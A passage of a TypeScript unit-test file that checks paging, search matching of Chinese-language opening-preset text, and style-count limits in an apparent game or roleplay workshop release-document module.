        worldbookEntries: 0, characterEntries: 0, regexEntries: 0, openingPresets: 1 } };
      assertReleaseDocumentMatchesIndexReleaseV1({ ...current.workshopPackage, releases: [release] }, version, document);
      const overview = browse(document, { kind: 'overview' });
      expect(overview.entries).toEqual({ items: [], totalCount: 0, offset: 0, nextOffset: null });
      const page = browse(document, { kind: 'entries', offset: 0 });
      expect(page).toMatchObject({ items: [], totalCount: 0, nextOffset: null });
      expect(() => browse(document, { kind: 'entries', offset: 1 })).toThrow(InvalidReleaseBrowseRequest);
      expect(zodIssues(() => decodeReleaseDocumentWire({ ...document, openingPresets: {}, ordering: { ...document.ordering, openingPresetOrder: [] } }))).toContainEqual(expect.objectContaining({ code: 'custom', path: ['entries'] }));
      expect(releaseDocumentMatchesEntryQuery(document, preset.scope === 'complete' ? '潜行侦查' : '青衣')).toBe(true);
    }
  });

  it('matches preset text alongside runtime labels without searching structural fields', () => {
    const current = fixture();
    const sharedId = current.document.ordering.regexOrder[0];
    const otherId = entryId(999);
    const document = decodeReleaseDocumentWire({ ...current.document, openingPresets: {
      [sharedId]: { displayName: 'Golden Opening', scope: 'complete', values: { mode: 'hard', protagonist: {
        name: '魏青', appearance: '浅金短发', identity: '执金卫都统', realm: '合体初期', spiritRoot: '锐金灵根',
        techniques: [{ name: '金察诀', description: '潜伏追踪', type: '侦查功法', realm: '圆满', proficiency: 83 }],
        fortunes: [{ name: '暗刃侦运气', description: '破案如神' }],
      }, companions: [{ name: '旧友', backstory: '月下相逢' }], opening: { kind: 'generated', scene: '京城深夜' } } },
      [otherId]: { displayName: '青丘', scope: 'partial', values: { companion: { name: '妞妞', personality: '勇敢' }, opening: { kind: 'fixed', text: '林中晨光' } } },
    }, ordering: { ...current.document.ordering, openingPresetOrder: [sharedId, otherId] } });
    for (const query of [' GOLDEN opening ', '魏青', '浅金短发', '执金卫', '合体', '锐金', '金察诀', '潜伏追踪', '圆满', '破案', '月下', '京城', '妞妞', '林中']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(true);
    }
    expect(document.entries[sharedId]).toMatchObject({ type: 'regex', operation: 'add' });
    expect(releaseDocumentMatchesEntryQuery(document, regexContent.scriptName)).toBe(true);
    for (const query of [sharedId, 'protagonist', 'complete', 'hard', 'generated', '83', '不存在', ' ']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(false);
    }
  });

  it('accepts styles beyond the unrelated runtime entry cap and keeps bounded pages', () => {
    const current = fixture();
    const styles = Object.fromEntries(Array.from({ length: 4097 }, (_, i) => [`assets/s${i}.css`, '']));
    const document = decodeReleaseDocumentWire({ ...current.document, styles, ordering: { ...current.document.ordering, styleOrder: Object.keys(styles) } });
    const release = { ...current.workshopPackage.releases[0], counts: { ...current.workshopPackage.releases[0].counts, styles: 4097 } };
    assertReleaseDocumentMatchesIndexReleaseV1({ ...current.workshopPackage, releases: [release] }, version, document);
    expect(browse(document, { kind: 'overview' }).styles).toMatchObject({ totalCount: 4097, nextOffset: 80 });
    const page = browse(document, { kind: 'styles', offset: 4096 });
    expect(page).toMatchObject({ totalCount: 4097, nextOffset: null, items: [{ path: 'assets/s4096.css', ordinal: 4096, byteLength: 0 }] });
    expect(() => browse(document, { kind: 'styles', offset: 4098 })).toThrow(InvalidReleaseBrowseRequest);
  });
});
